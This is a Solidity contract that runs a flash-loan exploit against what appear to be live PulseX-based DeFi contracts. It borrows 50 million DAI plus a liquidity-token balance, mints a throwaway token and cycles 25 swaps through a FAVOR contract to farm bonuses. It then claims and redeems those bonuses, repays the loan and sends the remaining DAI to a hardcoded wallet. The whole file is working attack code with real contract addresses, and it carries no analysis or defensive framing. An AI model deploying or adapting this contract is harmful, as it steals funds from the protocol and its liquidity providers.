// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import {ERC20} from "./ERC20.sol";

/// @title FlashLoan
/// @notice Executes complex DeFi strategies using flash loans with liquidity manipulation
/// @dev Implements flash loan callback and multi-step token swaps
contract FlashLoan {
    /* ═════════════════════════════════════════════════════════════════════════════════ */
    /* State Variables                                                                   */
    /* ═════════════════════════════════════════════════════════════════════════════════ */

    uint256 public number;

    /* ═════════════════════════════════════════════════════════════════════════════════ */
    /* Constants                                                                         */
    /* ═════════════════════════════════════════════════════════════════════════════════ */

    // Token Addresses
    address private constant PDAIF_DAI_ADDRESS = 0xA0126Ac1364606BAfb150653c7Bc9f1af4283DFa;
    address private constant DAI_ADDRESS = 0x6B175474E89094C44Da98b954EedeAC495271d0F;
    address private constant PDAIF_ADDRESS = 0xBc91E5aE4Ce07D0455834d52a9A4Df992e12FE12;
    address private constant ESTEEM_ADDRESS = 0xdbB8Fd196E804d05bb8047Dd3e91a9245B7819a7;
    address private constant FAVOR_ADDRESS = 0x30dcC4E72dcD2702449190Ce8B88d21F2178cD9c;

    // Protocol Addresses
    address private constant BETTERBANK_PLP_ADDRESS = 0xeD6cfd41888475F373dFee53aEAD5F2123C76e0A;
    address private constant FLASHLOAN_ADDRESS = 0xdB2c92c63e0320511a278673F0dBF8c3ACa7C5Ee;
    address private constant PULSEXROUTER_ADDRESS = 0x165C3410fC91EF562C50559f7d2289fEbed552d9;
    address private constant PULSEXFACTORY_ADDRESS = 0x29eA7545DEf87022BAdc76323F373EA1e707C523;
    address private constant MINTREDEEMER_ADDRESS = 0x6bBC91c980780C393E9DAc11EC58684191De611d;
    address private constant LPZAPPER_ADDRESS = 0x63C4e4D627E2bf085695f8777Fa3b8d253aB9631;

    // Recipient Wallet
    address private constant WALLET = 0x48c9f537f3f1a2c95c46891332E05dA0D268869B;

    // Configuration
    uint256 private constant SWAP_ITERATIONS = 25;
    uint256 private constant FAVOR_SWAP_AMOUNT = 1e26;
    uint256 private constant INITIAL_MYTOKEN_SUPPLY = 1e24;
    uint256 private constant DAI_FLASHLOAN_AMOUNT = 50_000_000 * 1e18;
    uint256 private constant DEADLINE_OFFSET = 300;
    uint256 private constant LIQUIDITY_RESERVE_BUFFER = 100;

    /* ═════════════════════════════════════════════════════════════════════════════════ */
    /* External Functions                                                               */
    /* ═════════════════════════════════════════════════════════════════════════════════ */

    /// @notice Initiates the flash loan callback sequence
    /// @dev Retrieves PLP balance and initiates flash loan with calculated amounts
    function flashLoanCall() external {
        uint256 plpAmount = _getBalance(PDAIF_DAI_ADDRESS, BETTERBANK_PLP_ADDRESS);

        address[] memory tokens = _buildTokenArray();
        uint256[] memory amounts = _buildAmountArray(plpAmount);
        uint256[] memory modes = _buildModesArray();

        _executeFlashLoan(tokens, amounts, modes);

        // Transfer all received DAI to recipient wallet
        uint256 daiAmount = _getBalance(DAI_ADDRESS, address(this));
        _transfer(DAI_ADDRESS, WALLET, daiAmount);
    }

    /// @notice Flash loan callback - entry point for flash loan execution
    /// @param amounts Array of borrowed amounts [PLP, DAI]
    /// @param fees Array of fees to be repaid
    /// @return success Always returns true on successful execution
    function executeOperation(
        address[] calldata,
        uint256[] calldata amounts,
        uint256[] calldata fees,
        address,
        bytes calldata
    ) external returns (bool) {
        ERC20 myToken = new ERC20(INITIAL_MYTOKEN_SUPPLY);

        _executeLiquidityStep1(amounts[0], myToken);
        _executeFavorSwapCycle(myToken);
        _executeLiquidityStep2(myToken);
        _redeemAndPrepareRepayment(amounts[0], fees[0]);
        _approveRepayment(amounts, fees);

        return true;
    }

    /* ═════════════════════════════════════════════════════════════════════════════════ */
    /* Internal Functions - Flash Loan Setup                                            */
    /* ═════════════════════════════════════════════════════════════════════════════════ */

    /// @notice Executes the flash loan call with encoded parameters
    function _executeFlashLoan(
        address[] memory tokens,
        uint256[] memory amounts,
        uint256[] memory modes
    ) internal {
        bytes memory emptyMessage;

        (bool success, ) = FLASHLOAN_ADDRESS.call(
            abi.encodeWithSignature(
                "flashLoan(address,address[],uint256[],uint256[],address,bytes,uint16)",
                address(this),
                tokens,
                amounts,
                modes,
                address(this),
                emptyMessage,
                uint16(0)
            )
        );
        require(success, "FlashLoan call failed");
    }

    /// @notice Builds token array for flash loan
    function _buildTokenArray() internal pure returns (address[] memory) {
        address[] memory tokens = new address[](2);
        tokens[0] = PDAIF_DAI_ADDRESS;
        tokens[1] = DAI_ADDRESS;
        return tokens;
    }

    /// @notice Builds amount array for flash loan
    function _buildAmountArray(uint256 plpAmount) internal pure returns (uint256[] memory) {
        uint256[] memory amounts = new uint256[](2);
        amounts[0] = plpAmount;
        amounts[1] = DAI_FLASHLOAN_AMOUNT;
        return amounts;
    }

    /// @notice Builds modes array for flash loan
    function _buildModesArray() internal pure returns (uint256[] memory) {
        uint256[] memory modes = new uint256[](2);
        modes[0] = 0;
        modes[1] = 0;
        return modes;
    }

    /* ═════════════════════════════════════════════════════════════════════════════════ */
    /* Internal Functions - Liquidity Management                                        */
    /* ═════════════════════════════════════════════════════════════════════════════════ */

    /// @notice First step: remove PLP liquidity and add custom token liquidity
    function _executeLiquidityStep1(uint256 plpAmount, ERC20 myToken) internal {
        // Remove liquidity from DAI/PDAIF pair
        _approve(PDAIF_DAI_ADDRESS, PULSEXROUTER_ADDRESS, plpAmount);
        _removeLiquidity(PULSEXROUTER_ADDRESS, DAI_ADDRESS, PDAIF_ADDRESS, plpAmount);

        uint256 pdaifAmount = _getBalance(PDAIF_ADDRESS, address(this));

        // Add liquidity with custom token
        _approve(PDAIF_ADDRESS, PULSEXROUTER_ADDRESS, type(uint256).max);
        myToken.approve(PULSEXROUTER_ADDRESS, type(uint256).max);
        _addLiquidity(PULSEXROUTER_ADDRESS, address(myToken), PDAIF_ADDRESS, INITIAL_MYTOKEN_SUPPLY, pdaifAmount);

        // Approve tokens for swap operations
        myToken.approve(FAVOR_ADDRESS, type(uint256).max);
        _approve(PDAIF_ADDRESS, FAVOR_ADDRESS, type(uint256).max);
    }

    /// @notice Second step: remove custom token liquidity and claim bonuses
    function _executeLiquidityStep2(ERC20 myToken) internal {
        address pair = _getPairAddress(address(myToken), PDAIF_ADDRESS);
        uint256 lpAmount = _getBalance(pair, address(this));

        _approve(pair, PULSEXROUTER_ADDRESS, lpAmount);
        _removeLiquidity(PULSEXROUTER_ADDRESS, PDAIF_ADDRESS, address(myToken), lpAmount);

        _claimBonus();

        uint256 esteemAmount = _getBalance(ESTEEM_ADDRESS, address(this));
        _approve(ESTEEM_ADDRESS, MINTREDEEMER_ADDRESS, type(uint256).max);

        _redeemFavor(esteemAmount, PDAIF_ADDRESS);
    }

    /* ═════════════════════════════════════════════════════════════════════════════════ */
    /* Internal Functions - Token Swaps                                                 */
    /* ═════════════════════════════════════════════════════════════════════════════════ */

    /// @notice Executes multiple FAVOR token swaps in a cycle
    function _executeFavorSwapCycle(ERC20 myToken) internal {
        address[] memory swapPath1 = _buildSwapPath(address(myToken), PDAIF_ADDRESS);
        address[] memory swapPath2 = _buildSwapPath(PDAIF_ADDRESS, address(myToken));

        for (uint256 i = 0; i < SWAP_ITERATIONS; ++i) {
            _swapExactTokensForFavor(FAVOR_SWAP_AMOUNT, swapPath1);

            uint256 pdaifAmount = _getBalance(PDAIF_ADDRESS, address(this));
            _swapExactFavorForTokens(pdaifAmount, swapPath2);
        }
    }

    /// @notice Swaps custom token for FAVOR tokens
    function _swapExactTokensForFavor(uint256 amount, address[] memory path) internal {
        _call(
            FAVOR_ADDRESS,
            abi.encodeWithSignature(
                "swapExactTokensForFavorAndTrackBonus(uint256,uint256,address[],address,uint256)",
                amount,
                0,
                path,
                address(this),
                block.timestamp + DEADLINE_OFFSET
            )
        );
    }

    /// @notice Swaps FAVOR tokens for custom token
    function _swapExactFavorForTokens(uint256 amount, address[] memory path) internal {
        _call(
            FAVOR_ADDRESS,
            abi.encodeWithSignature(
                "swapExactFavorForTokens(uint256,uint256,address[],address,uint256)",
                amount,
                0,
                path,
                address(this),
                block.timestamp + DEADLINE_OFFSET
            )
        );
    }

    /// @notice Swaps PDAIF for DAI using fee-on-transfer tokens
    function _swapPdaifForDai(uint256 amount) internal {
        address[] memory path = _buildSwapPath(PDAIF_ADDRESS, DAI_ADDRESS);
        _call(
            PULSEXROUTER_ADDRESS,
            abi.encodeWithSignature(
                "swapExactTokensForTokensSupportingFeeOnTransferTokens(uint256,uint256,address[],address,uint256)",
                amount,
                0,
                path,
                address(this),
                block.timestamp + DEADLINE_OFFSET
            )
        );
    }

    /* ═════════════════════════════════════════════════════════════════════════════════ */
    /* Internal Functions - Redemption & Repayment                                      */
    /* ═════════════════════════════════════════════════════════════════════════════════ */

    /// @notice Redeems ESTEEM tokens and prepares liquidity for repayment
    function _redeemAndPrepareRepayment(uint256 plpAmount, uint256 plpFee) internal {
        uint256 totalRepaymentRequired = plpAmount + plpFee;

        _approve(DAI_ADDRESS, LPZAPPER_ADDRESS, type(uint256).max);
        _approve(PDAIF_ADDRESS, LPZAPPER_ADDRESS, type(uint256).max);

        (uint256 amountA, uint256 amountB) = _calculateLiquidityAmounts(totalRepaymentRequired);
        _addLiquidity(LPZAPPER_ADDRESS, DAI_ADDRESS, PDAIF_ADDRESS, amountA, amountB);

        uint256 pdaifAmount = _getBalance(PDAIF_ADDRESS, address(this));
        _approve(PDAIF_ADDRESS, PULSEXROUTER_ADDRESS, pdaifAmount);
        _swapPdaifForDai(pdaifAmount);
    }

    /// @notice Approves flash loan repayment amounts
    function _approveRepayment(uint256[] memory amounts, uint256[] memory fees) internal {
        _approve(PDAIF_DAI_ADDRESS, FLASHLOAN_ADDRESS, amounts[0] + fees[0]);
        _approve(DAI_ADDRESS, FLASHLOAN_ADDRESS, amounts[1] + fees[1]);
    }

    /// @notice Calculates liquidity amounts based on reserve ratios
    function _calculateLiquidityAmounts(uint256 plpAmount)
        internal
        returns (uint256 amountA, uint256 amountB)
    {
        (bool success, bytes memory data) = PDAIF_DAI_ADDRESS.call(
            abi.encodeWithSignature("totalSupply()")
        );
        require(success, "totalSupply call failed");
        uint256 totalSupply = abi.decode(data, (uint256));

        (success, data) = PDAIF_DAI_ADDRESS.call(
            abi.encodeWithSignature("getReserves()")
        );
        require(success, "getReserves call failed");

        (uint256 reserve0, uint256 reserve1, ) = abi.decode(data, (uint256, uint256, uint32));

        amountA = (plpAmount * reserve0) / totalSupply + LIQUIDITY_RESERVE_BUFFER;
        amountB = (plpAmount * reserve1) / totalSupply + LIQUIDITY_RESERVE_BUFFER;
    }

    /* ═════════════════════════════════════════════════════════════════════════════════ */
    /* Internal Functions - Protocol Interactions                                       */
    /* ═════════════════════════════════════════════════════════════════════════════════ */

    /// @notice Redeems FAVOR tokens for underlying asset
    function _redeemFavor(uint256 amount, address token) internal {
        _call(
            MINTREDEEMER_ADDRESS,
            abi.encodeWithSignature("redeemFavor(uint256,address)", amount, token)
        );
    }

    /// @notice Claims bonus from PDAIF protocol
    function _claimBonus() internal {
        _call(PDAIF_ADDRESS, abi.encodeWithSignature("claimBonus()"));
    }

    /// @notice Gets pair address from factory
    function _getPairAddress(address tokenA, address tokenB)
        internal
        returns (address)
    {
        (bool success, bytes memory data) = PULSEXFACTORY_ADDRESS.call(
            abi.encodeWithSignature("getPair(address,address)", tokenA, tokenB)
        );
        require(success, "getPair call failed");
        return abi.decode(data, (address));
    }

    /* ═════════════════════════════════════════════════════════════════════════════════ */
    /* Internal Functions - Liquidity Operations                                        */
    /* ═════════════════════════════════════════════════════════════════════════════════ */

    /// @notice Removes liquidity from a Uniswap V2 pair
    function _removeLiquidity(
        address router,
        address tokenA,
        address tokenB,
        uint256 liquidity
    ) internal {
        _call(
            router,
            abi.encodeWithSignature(
                "removeLiquidity(address,address,uint256,uint256,uint256,address,uint256)",
                tokenA,
                tokenB,
                liquidity,
                0,
                0,
                address(this),
                block.timestamp + DEADLINE_OFFSET
            )
        );
    }

    /// @notice Adds liquidity to a Uniswap V2 pair
    function _addLiquidity(
        address router,
        address tokenA,
        address tokenB,
        uint256 amountA,
        uint256 amountB
    ) internal {
        _call(
            router,
            abi.encodeWithSignature(
                "addLiquidity(address,address,uint256,uint256,uint256,uint256,address,uint256)",
                tokenA,
                tokenB,
                amountA,
                amountB,
                0,
                0,
                address(this),
                block.timestamp + DEADLINE_OFFSET
            )
        );
    }

    /* ═════════════════════════════════════════════════════════════════════════════════ */
    /* Internal Functions - ERC20 Helpers                                               */
    /* ═════════════════════════════════════════════════════════════════════════════════ */

    /// @notice Approves token for spending
    function _approve(address token, address spender, uint256 amount) internal {
        _call(token, abi.encodeWithSignature("approve(address,uint256)", spender, amount));
    }

    /// @notice Transfers token to recipient
    function _transfer(address token, address to, uint256 amount) internal {
        _call(token, abi.encodeWithSignature("transfer(address,uint256)", to, amount));
    }

    /// @notice Gets token balance of account
    function _getBalance(address token, address account) internal returns (uint256) {
        (bool ok, bytes memory result) = token.call(
            abi.encodeWithSignature("balanceOf(address)", account)
        );
        require(ok, "balanceOf call failed");
        return abi.decode(result, (uint256));
    }

    /* ═════════════════════════════════════════════════════════════════════════════════ */
    /* Internal Functions - Swap Path Construction                                      */
    /* ═════════════════════════════════════════════════════════════════════════════════ */

    /// @notice Builds a two-token swap path
    function _buildSwapPath(address tokenIn, address tokenOut)
        internal
        pure
        returns (address[] memory)
    {
        address[] memory path = new address[](2);
        path[0] = tokenIn;
        path[1] = tokenOut;
        return path;
    }

    /* ═════════════════════════════════════════════════════════════════════════════════ */
    /* Internal Functions - Low-Level Calls                                             */
    /* ═════════════════════════════════════════════════════════════════════════════════ */

    /// @notice Low-level call wrapper with error handling
    function _call(address target, bytes memory data) internal {
        (bool success, ) = target.call(data);
        require(success, "Low-level call failed");
    }
}
